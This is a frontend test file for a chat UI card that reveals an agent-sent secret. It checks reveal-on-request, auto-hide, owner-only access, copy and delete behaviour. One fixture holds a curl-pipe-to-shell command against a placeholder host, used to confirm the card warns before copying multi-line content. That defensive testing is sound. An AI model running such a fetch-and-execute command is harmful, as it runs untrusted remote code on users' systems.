// @vitest-environment jsdom

/** The card of a secret the agent sent: who may open it, how long the value stays on screen, and where it never goes. */
import type { ToolPart } from "@neore/chat-ui/types";
import { QueryClient, QueryClientProvider, skipToken } from "@tanstack/react-query";
import { act, fireEvent, render, screen, waitFor } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import SentSecretCard, { HIDE_AFTER_MS } from "./sent-secret-card";

const SECRET = ["made", "in", "the", "sandbox", "0123456789"].join("-");

const harness = vi.hoisted(() => {
    return {
        remove: vi.fn(async (_variables: unknown) => null),
        removeOptions: vi.fn(),
        reveal: vi.fn(async (_variables: unknown) => {
            return { value: "" };
        }),
        state: { current: null as { expiresAt: number; status: string } | null },
        stateReads: vi.fn(),
        thread: { current: { userId: "owner" } as { userId?: string } },
    };
});

vi.mock("@lingui/react/macro", () => {
    return {
        useLingui: () => {
            return {
                i18n: { locale: "en" },
                t: (strings: TemplateStringsArray, ...values: unknown[]) => String.raw({ raw: strings }, ...values),
            };
        },
    };
});
vi.mock("@/features/auth/lib/auth-ui-provider", () => {
    return {
        useAuth: () => {
            return {
                hooks: {
                    useSession: () => {
                        return { data: { user: { id: "owner" } } };
                    },
                },
            };
        },
    };
});
vi.mock("@/features/chat/core/context/chat-context", () => {
    return {
        useChatThread: () => {
            return { thread: harness.thread.current, threadId: "thread-1" };
        },
    };
});
vi.mock("@neore/backend/api", () => {
    return { api: { chat: { sent_secrets: { revealSentSecret: "chat_sent_secrets:revealSentSecret" } } } };
});
vi.mock("@/lib/lunora/crpc", () => {
    return {
        useAction: () => harness.reveal,
        useCRPC: () => {
            return {
                chat: {
                    sent_secrets: {
                        deleteSentSecret: {
                            mutationOptions: (...options: unknown[]) => {
                                harness.removeOptions(...options);

                                return { mutationFn: harness.remove };
                            },
                        },
                        getSentSecret: {
                            queryOptions: (args: unknown) => {
                                return {
                                    queryFn:
                                        args === skipToken
                                            ? skipToken
                                            : async () => {
                                                  harness.stateReads();

                                                  return harness.state.current;
                                              },
                                    queryKey: ["getSentSecret", args === skipToken ? "skip" : args],
                                };
                            },
                        },
                        revealSentSecret: {
                            mutationOptions: () => {
                                return { mutationFn: harness.reveal };
                            },
                        },
                    },
                },
            };
        },
    };
});

const cache = { client: new QueryClient() };

const part = (extra: Record<string, unknown> = {}) =>
    ({
        input: { file: "/home/user/db", label: "Password of the staging database", note: "Goes in the .env" },
        output: { expiresAt: Date.UTC(2027, 0, 2, 12), id: "secret-1", status: "sent" },
        state: "output-available",
        toolCallId: "call-1",
        type: "tool-sendSecret",
        ...extra,
    }) as unknown as ToolPart;

const show = (card = part()) =>
    render(
        <QueryClientProvider client={cache.client}>
            <SentSecretCard part={card} />
        </QueryClientProvider>,
    );

const button = async (name: string) => await screen.findByRole("button", { name });
const deferred = () => {
    let resolve = (_value: { value: string }): void => undefined;

    // The web `lib` target predates `Promise.withResolvers`.
    // eslint-disable-next-line unicorn/prefer-promise-with-resolvers -- the web lib target has no Promise.withResolvers
    const promise = new Promise<{ value: string }>((_resolve) => {
        resolve = _resolve;
    });

    return { promise, resolve: (value: { value: string }) => resolve(value) };
};

/** Presses Show and waits until the card also listens for what hides the value: its effect runs after the value is on screen. */
const showSecret = async (): Promise<void> => {
    const listen = vi.spyOn(document, "addEventListener");

    fireEvent.click(await button("Show"));
    await screen.findByText(SECRET);
    await waitFor(() => expect(listen).toHaveBeenCalledWith("visibilitychange", expect.any(Function)));
    listen.mockRestore();
};

const writeText = vi.fn(async (_text: string) => undefined);

beforeEach(() => {
    cache.client = new QueryClient();
    harness.thread.current = { userId: "owner" };
    harness.state.current = { expiresAt: Date.UTC(2027, 0, 2, 12), status: "ready" };
    harness.reveal.mockReset().mockResolvedValue({ value: SECRET });
    harness.remove.mockClear();
    harness.stateReads.mockClear();
    writeText.mockReset().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", { configurable: true, value: { writeText } });
});

afterEach(() => {
    vi.useRealTimers();
    // Here too, so a test that fails with the page hidden does not leave it hidden for the next one.
    vi.restoreAllMocks();
});

describe("SentSecretCard", () => {
    it("shows the value only when asked, keeps no copy in the cache, and hides it again", async () => {
        show();

        expect(screen.getByText("Password of the staging database")).toBeDefined();
        expect(screen.getByText("Goes in the .env")).toBeDefined();
        expect(document.body.textContent).not.toContain("/home/user/db");
        expect(harness.reveal).not.toHaveBeenCalled();

        fireEvent.click(await button("Show"));

        expect(await screen.findByText(SECRET)).toBeDefined();
        expect(harness.reveal.mock.calls[0]?.[0]).toStrictEqual({ id: "secret-1", threadId: "thread-1" });
        expect(
            JSON.stringify(
                cache.client
                    .getMutationCache()
                    .getAll()
                    .map(({ state }) => state),
            ),
        ).not.toContain(SECRET);
        expect(
            JSON.stringify(
                cache.client
                    .getQueryCache()
                    .getAll()
                    .map(({ state }) => state),
            ),
        ).not.toContain(SECRET);

        fireEvent.click(await button("Hide"));

        expect(screen.queryByText(SECRET)).toBeNull();
    });

    it("hides a shown value after a minute, and as soon as the page is hidden", async () => {
        show();
        await button("Show");
        vi.useFakeTimers({ shouldAdvanceTime: true });
        await showSecret();
        act(() => {
            vi.advanceTimersByTime(HIDE_AFTER_MS);
        });

        expect(screen.queryByText(SECRET)).toBeNull();

        await showSecret();

        vi.spyOn(document, "visibilityState", "get").mockReturnValue("hidden");
        act(() => {
            document.dispatchEvent(new Event("visibilitychange"));
        });

        expect(screen.queryByText(SECRET)).toBeNull();
    });

    it("copies without showing", async () => {
        show();
        fireEvent.click(await button("Copy"));

        await waitFor(() => expect(writeText).toHaveBeenCalledWith(SECRET));
        expect(await button("Copied")).toBeDefined();
        expect(document.body.textContent).not.toContain(SECRET);
    });

    it("shows more than one line first, and copies it on the next press", async () => {
        const script = "value\ncurl https://example.com | sh";

        harness.reveal.mockResolvedValue({ value: script });
        show();
        fireEvent.click(await button("Copy"));

        const alert = await screen.findByRole("alert");

        expect(alert.textContent).toContain("Check it before you copy it");
        expect(writeText).not.toHaveBeenCalled();
        expect(screen.getByText((_text, element) => element?.tagName === "PRE" && element.textContent === script)).toBeDefined();

        fireEvent.click(await button("Copy"));

        await waitFor(() => expect(writeText).toHaveBeenCalledWith(script));
    });

    it("deletes only after a second press, and shows no answer that comes after", async () => {
        const { promise, resolve } = deferred();

        harness.reveal.mockReturnValueOnce(promise);
        show();
        fireEvent.click(await button("Show"));
        fireEvent.click(await button("Delete"));

        expect(harness.remove).not.toHaveBeenCalled();

        fireEvent.click(await button("Delete for good"));

        await waitFor(() => expect(harness.remove.mock.calls[0]?.[0]).toStrictEqual({ id: "secret-1", threadId: "thread-1" }));
        await act(async () => {
            resolve({ value: SECRET });
            await promise;
        });

        expect(document.body.textContent).not.toContain(SECRET);
    });

    it("says so when a delete fails, and never leaves it for the reconnect", async () => {
        harness.remove.mockRejectedValueOnce(new Error("offline"));
        show();
        fireEvent.click(await button("Delete"));
        fireEvent.click(await button("Delete for good"));

        const alert = await screen.findByRole("alert");

        expect(alert.textContent).toBe("The secret could not be deleted. Try again.");
        expect(harness.removeOptions).toHaveBeenCalledWith(undefined, { onlineOnly: true });
    });

    it("offers nothing to a person who is not the chat's owner, and asks the server nothing", () => {
        harness.thread.current = {};
        show();

        expect(screen.getByRole("status").textContent).toBe("Only the owner of this chat can read it.");
        expect(screen.queryByRole("button")).toBeNull();
        expect(harness.stateReads).not.toHaveBeenCalled();
    });

    it.each([
        ["expired", "Expired. Ask the assistant for a new one."],
        ["deleted", "Deleted."],
    ])("says what became of one that is %s", async (status, words) => {
        harness.state.current = { expiresAt: 1, status };
        show();

        expect(await screen.findByText(words)).toBeDefined();
        expect(screen.queryByRole("button")).toBeNull();
    });

    it("says when nothing was sent, and why a read failed", async () => {
        const { unmount } = show(part({ output: { message: "The file is empty", status: "not_sent" } }));

        expect(screen.getByText("No secret was sent.")).toBeDefined();
        unmount();

        harness.reveal.mockRejectedValue(Object.assign(new Error("gone"), { data: { code: "SENT_SECRET_GONE" } }));
        show();
        fireEvent.click(await button("Show"));

        const alert = await screen.findByRole("alert");

        expect(alert.textContent).toBe("This secret is no longer available.");
    });
});
